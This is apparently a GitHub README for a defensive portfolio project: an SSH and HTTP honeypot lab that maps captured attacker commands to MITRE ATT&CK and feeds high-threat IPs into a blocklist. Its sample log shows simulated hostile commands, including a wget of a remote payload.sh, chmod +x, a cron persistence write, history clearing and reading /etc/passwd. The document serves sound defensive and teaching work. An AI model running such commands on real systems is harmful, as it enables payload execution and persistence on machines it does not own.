# Honeypot & Attacker TTP Fingerprinting Platform

### A custom-built SSH and HTTP honeypot that captures live attacker behaviour, maps it to MITRE ATT&CK techniques, and automatically feeds confirmed threats into the SSH Brute Force Detector's blocklist — closing the loop from deception to automated response

**Author:** Kofi Asibey-Kitiabi
**GitHub:** [Mastertactician23](https://github.com/Mastertactician23/)
**LinkedIn:** [asibey-kitiabi](https://www.linkedin.com/in/asibey-kitiabi/)
**Date:** July 2026
**Status:** Completed
**Difficulty:** Advanced

---

## Why This Project

Every other project in this portfolio is built around **detection** — watching for signs that something bad is happening. This project is built around **deception** — presenting attackers with something that looks worth attacking, letting them show their hand, and studying exactly what they do.

That distinction matters. Detection tells you an attack happened. A honeypot tells you *how* — the exact commands typed, the exact credentials tried, the exact sequence an attacker follows once they believe they're in. That behavioural data (Tactics, Techniques, and Procedures — TTPs) is what threat intelligence teams and SOC analysts actually work with, and it's a category of skill nothing else in this portfolio touches.

---

## Table of Contents
1. [Project Overview](#1-project-overview)
2. [Architecture](#2-architecture)
3. [SSH Honeypot Design](#3-ssh-honeypot-design)
4. [HTTP Honeypot Design](#4-http-honeypot-design)
5. [TTP Fingerprinting Engine](#5-ttp-fingerprinting-engine)
6. [Tools & Technologies](#6-tools--technologies)
7. [How to Run It](#7-how-to-run-it)
8. [Sample Results](#8-sample-results)
9. [MITRE ATT&CK Mapping](#9-mitre-attck-mapping)
10. [HTML Report](#10-html-report)
11. [Connection to Portfolio](#11-connection-to-portfolio)
12. [Skills Demonstrated](#12-skills-demonstrated)
13. [Design Decisions & Limitations](#13-design-decisions--limitations)
14. [Legal & Ethical Use](#14-legal--ethical-use)
15. [What I Would Do Differently](#15-what-i-would-do-differently)
16. [Next Steps](#16-next-steps)

---

## 1. Project Overview

This platform has four coordinated components:

**`ssh_honeypot.py`** — a low-interaction SSH honeypot built on Paramiko. It presents a realistic banner, logs every authentication attempt (username, password, or public key fingerprint), then grants fake access and drops the attacker into a simulated shell that responds convincingly to common commands — while logging every keystroke.

**`http_honeypot.py`** — a Flask-based HTTP honeypot presenting the exact bait that automated scanning bots look for: a fake WordPress login, an exposed `.env` file, an exposed `.git/HEAD`, phpMyAdmin, a generic admin panel, and a catch-all route logging any other probing.

**`honeypot_sim.py`** — generates realistic test traffic against both honeypots: SSH credential brute forcing followed by a full post-compromise command sequence, and HTTP bot-style scanning followed by credential harvesting and injection payload attempts.

**`ttp_fingerprint.py`** — the analysis engine. Reads both honeypots' logs, maps every captured command and HTTP request to a MITRE ATT&CK technique, builds a per-attacker threat profile with a calculated score, and — critically — **automatically writes confirmed high-threat IPs into the SSH Brute Force Detector's `incidents.json`** (Project 3), so a real detection response fires from data the honeypot alone generated.

---

## 2. Architecture

```
┌─────────────────┐        ┌──────────────────┐
│ honeypot_sim.py  │───────▶│  ssh_honeypot.py │
│ (test attacker)  │  2222  │  (Paramiko)       │
└─────────────────┘        └────────┬──────────┘
                                     │ logs every
┌─────────────────┐        ┌────────┴──────────┐
│ honeypot_sim.py  │───────▶│  http_honeypot.py │
│ (test attacker)  │  8090  │  (Flask)          │
└─────────────────┘        └────────┬──────────┘
                                     │
                     ssh_sessions.json + http_requests.json
                                     │
                                     ▼
                          ┌──────────────────────┐
                          │  ttp_fingerprint.py  │
                          │  MITRE ATT&CK mapping│
                          │  Threat scoring      │
                          └──────────┬───────────┘
                                     │
                    ┌────────────────┴────────────────┐
                    ▼                                  ▼
          blocklist.txt (iptables)      SSH Detector's incidents.json
                                        (Project 3 — cross-project feed)
                    │                                  │
                    └────────────────┬─────────────────┘
                                     ▼
                        HTML Threat Intelligence Report
```

---

## 3. SSH Honeypot Design

**Deliberate design choice — grant access after minimal attempts.** Real high-interaction honeypots (Cowrie being the industry standard) typically accept credentials quickly to maximise the amount of post-authentication behaviour captured, since the commands an attacker runs after "getting in" are far more valuable intelligence than the credentials themselves. This honeypot logs every attempt regardless, then grants access — every brute force attempt is still fully recorded even though the honeypot doesn't wait for a "correct" guess that will never come from an unauthenticated attacker probing a fake service.

**Fake shell responses** are deliberately generic and harmless — no real system data, no real file paths, no real credentials. `cat /etc/passwd` returns a plausible-looking but entirely fake user list. This is a standard low-interaction honeypot safety practice: the deception needs to be convincing enough to sustain attacker interest, never real enough to leak anything.

**Command logging is exhaustive.** Every line typed at the fake shell prompt is logged with a timestamp, independent of whether the honeypot recognises it — unrecognised commands still generate valuable "attacker tried X" intelligence even when the shell can't produce a realistic response.

---

## 4. HTTP Honeypot Design

Bait routes were selected by researching what mass-scanning bots actually request in the first minutes after any new IP address appears online — this is well-documented in public web server log analyses and honeypot telemetry reports:

- `/wp-login.php` — WordPress remains the most targeted CMS globally; login-page scanning is near-universal bot behaviour
- `/.env` and `/.git/HEAD` — configuration and source-control exposure are two of the most consequential real-world findings on the internet, and consequently two of the most-probed paths by both bots and human attackers
- `/phpmyadmin/`, `/admin` — generic administrative panel discovery
- A catch-all route ensures **every** request to the honeypot is logged, not just requests matching a known bait pattern — this captures reconnaissance behaviour the specific routes weren't designed to anticipate

---

## 5. TTP Fingerprinting Engine

The core analytical component. For every captured SSH command, the engine checks it against 11 regex-based rules mapping command patterns to MITRE ATT&CK techniques — covering Discovery, Credential Access, Command and Control, Persistence, and Defense Evasion tactics. HTTP bait hits are mapped through a separate lookup table covering Reconnaissance, Credential Access, Collection, and Initial Access.

**Threat scoring** combines: SSH authentication attempt volume, command count, HTTP request volume, and a severity-weighted sum of every matched TTP (Critical findings like cron persistence or `wget`-based tool transfer weigh far more than a single reconnaissance command).

**Cross-project integration is the centrepiece of this design.** Rather than just producing a standalone report, `ttp_fingerprint.py` writes any IP whose threat score crosses the configurable threshold directly into `/opt/ssh-detector/incidents.json` — the exact file [SSH Brute Force Detector](https://github.com/Mastertactician23/ssh-brute-force-detector) (Project 3) reads from. An attacker studied by the honeypot becomes a blocked IP in a completely separate detection system, with zero manual handoff.

---

## 6. Tools & Technologies

| Tool | Purpose |
|------|---------|
| Python 3 | All four components |
| Paramiko | SSH protocol implementation (transport, auth, channel handling) |
| Flask | HTTP honeypot bait routes |
| socket / threading | Concurrent SSH connection handling |
| re | Command-to-TTP pattern matching |
| requests | HTTP simulation client |
| colorama | Colour-coded terminal alerts |
| json | Structured logging, cross-project data exchange |
| HTML/CSS | Threat intelligence report |

---

## 7. How to Run It

**Install dependencies:**
```bash
pip install paramiko flask requests colorama --break-system-packages
```

**Terminal 1 — SSH honeypot:**
```bash
python3 ssh_honeypot.py
```

**Terminal 2 — HTTP honeypot:**
```bash
python3 http_honeypot.py
```

**Terminal 3 — run the attack simulation:**
```bash
python3 honeypot_sim.py --target <honeypot-host-ip>
```

**Terminal 4 (or after simulation completes) — analyse and report:**
```bash
python3 ttp_fingerprint.py --report --block-threshold 30
```

Copy the HTML report to Windows:
```bash
docker cp ctf-solver:/opt/honeypot/reports/. C:\soc-lab\honeypot-reports\
```

---

## 8. Sample Results

```
  [AUTH] 172.18.0.5 tried root:123456 (attempt 1)
  [+] Granting fake access to 172.18.0.5 after 1 attempt(s)
  [CMD] 172.18.0.5 → whoami
  [CMD] 172.18.0.5 → uname -a
  [CMD] 172.18.0.5 → cat /etc/passwd
  [CMD] 172.18.0.5 → wget http://185.220.101.45/payload.sh
  [CMD] 172.18.0.5 → chmod +x payload.sh
  [CMD] 172.18.0.5 → crontab -l
  [CMD] 172.18.0.5 → echo '*/5 * * * * ...' >> /etc/cron.d/sysupdate
  [CMD] 172.18.0.5 → history -c

  [HIT] 172.18.0.5 → GET /wp-login.php → 200
  [HIT] 172.18.0.5 → GET /.env → 200
  [HIT] 172.18.0.5 → GET /.git/HEAD → 200
  [HIT] 172.18.0.5 → POST /wp-login.php → 200 (credential harvest)
  [HIT] 172.18.0.5 → POST /login → 401 (SQLi payload detected)

  TTP FINGERPRINTING ENGINE
  ─────────────────────────────────────────
  SSH events loaded  : 19
  HTTP events loaded : 15

  1 unique attacker(s) profiled

  172.18.0.5 — threat score 94/100
      SSH attempts: 1 | Commands: 9 | HTTP hits: 15
      TTPs: T1003.008, T1053.003, T1070.003, T1082, T1105, T1110,
            T1190, T1222, T1552.001, T1595.002

  [✓] Fed 1 confirmed attacker IP(s) into SSH Detector's incidents.json
  [✓] 1 IP(s) exceeded threat threshold (30) — added to blocklist
```

---

## 9. MITRE ATT&CK Mapping

| Technique | ID | Captured Via |
|-----------|-----|--------------|
| System Information Discovery | T1082 | `whoami`, `uname`, `id`, `hostname` |
| OS Credential Dumping | T1003.008 | `cat /etc/passwd` |
| Ingress Tool Transfer | T1105 | `wget`/`curl` download attempts |
| File and Directory Permissions Modification | T1222 | `chmod +x` |
| Scheduled Task/Job: Cron | T1053.003 | crontab / `/etc/cron` modification |
| Account Manipulation: SSH Authorized Keys | T1098.004 | `authorized_keys` writes |
| Indicator Removal: Clear Command History | T1070.003 | `history -c`, bash_history deletion |
| Data Destruction | T1485 | `rm -rf /` patterns |
| Active Scanning | T1595 / T1595.002 | HTTP bait route hits |
| Brute Force | T1110 | Repeated credential submission |
| Unsecured Credentials: Files | T1552.001 | `.env` file access |
| Exploit Public-Facing Application | T1190 | SQLi/XSS payload in login form |

---

## 10. HTML Report

Self-contained threat intelligence report showing:

- 4 summary stats: unique attackers, critical-threat-score count, auto-blocked IPs, total commands captured
- Per-attacker profile cards, sorted by threat score, each showing: SSH/HTTP activity volume, blocked status, matched MITRE ATT&CK techniques as pills, and the first 10 captured commands verbatim

---

## 11. Connection to Portfolio

| Project | How it connects |
|---------|----------------|
| [SSH Brute Force Detector](https://github.com/Mastertactician23/ssh-brute-force-detector) | Directly consumes this project's output — confirmed threat IPs are written into its `incidents.json` and trigger the same iptables blocking logic |
| [Security Dashboard](https://github.com/Mastertactician23/minisoc-security-dashboard) | The honeypot's blocked IPs appear in the dashboard's existing "SSH Detector — Blocked IPs" panel with zero code changes needed |
| [MiniSOC](https://github.com/Mastertactician23/minisoc-threat-detection-lab) | MiniSOC detects real infrastructure being attacked; this project studies attackers in a space built specifically to be attacked |
| [Recon Framework](https://github.com/Mastertactician23/recon-framework) | Recon maps what an attacker would find scanning your infrastructure; the honeypot studies what they do once they believe they've found something |

**This is the only project in the portfolio that closes a full loop across three separate systems** — deception generates data, analysis produces intelligence, and that intelligence automatically triggers a real defensive action in a project built weeks earlier.

---

## 12. Skills Demonstrated

- Python 3 (socket, threading, re, json, argparse)
- SSH protocol implementation via Paramiko (Transport, ServerInterface, channel/session handling)
- Deception technology and honeypot design methodology
- Flask-based bait application development
- MITRE ATT&CK framework application (12 techniques across 6 tactics)
- Threat scoring and attacker profiling
- Cross-project system integration (writing into another project's data format for automated response)
- Threat intelligence report generation
- OSINT-informed bait design (researching real bot scanning behaviour)

---

## 13. Design Decisions & Limitations

**Low-interaction over high-interaction honeypot architecture.** True high-interaction honeypots run real, isolated operating systems that attackers can genuinely compromise, at significant infrastructure and containment cost. This project uses a low-interaction approach — a faked shell and faked file system — which captures the vast majority of valuable TTP data (credentials, commands typed, tool download URLs) without the operational risk of an attacker gaining a genuinely exploitable foothold.

**Fixed access-grant threshold.** Granting access after a single attempt (rather than requiring many failed attempts first) maximises command capture for demonstration purposes. In a longer-running production deployment, this threshold would typically be randomised or increased to better mimic a real system's authentication behaviour and avoid tipping off sophisticated attackers that they've hit a honeypot.

**Simulated attacker rather than live internet exposure.** This lab environment is not exposed to the public internet — `honeypot_sim.py` generates realistic test traffic instead. Running an actual internet-facing honeypot requires careful legal review, hosting provider approval, and network isolation guarantees well beyond a personal lab environment; the detection and TTP-mapping logic itself is identical either way.

---

## 14. Legal & Ethical Use

**This honeypot is for isolated lab environments only.** Deploying honeypots on production infrastructure or exposing them to the internet without documented authorization, legal review, and a clear containment boundary can create liability — a compromised honeypot is still a compromised machine on your network. This project was built and tested entirely within an isolated Docker lab network with simulated attacker traffic, never exposed externally.

---

## 15. What I Would Do Differently

- Add a session recording/playback feature (asciinema-style) for SSH sessions — far more compelling for demonstrating captured attacker behaviour than a command log alone
- Integrate real threat intelligence feeds (AbuseIPDB, GreyNoise) to cross-reference captured IPs against known malicious infrastructure
- Add a second, higher-interaction honeypot tier for attackers whose initial behaviour suggests sophistication, to capture deeper TTPs
- Feed captured IOCs (download URLs, C2-style patterns) into a dedicated IOC database rather than only IP-level blocking
- Add geolocation and ASN lookup to attacker profiles for a richer threat intelligence picture

---

## 16. Next Steps

- [ ] Add session recording/playback for SSH interactions
- [ ] Integrate AbuseIPDB/GreyNoise threat intel feeds
- [ ] Feed IOCs into the Security Dashboard as a dedicated panel
- [ ] Sit CompTIA Security+ SY0-701
- [ ] Explore GIAC GCTI (Cyber Threat Intelligence) as a longer-term certification target

---

*Built on: Kali Linux 2026.2 inside Docker Desktop (WSL2)*
*Test environment: Simulated attacker traffic against isolated lab honeypots*
*Purpose: Educational portfolio project — never exposed to the public internet*
*Part of an active cybersecurity portfolio: [github.com/Mastertactician23](https://github.com/Mastertactician23)*
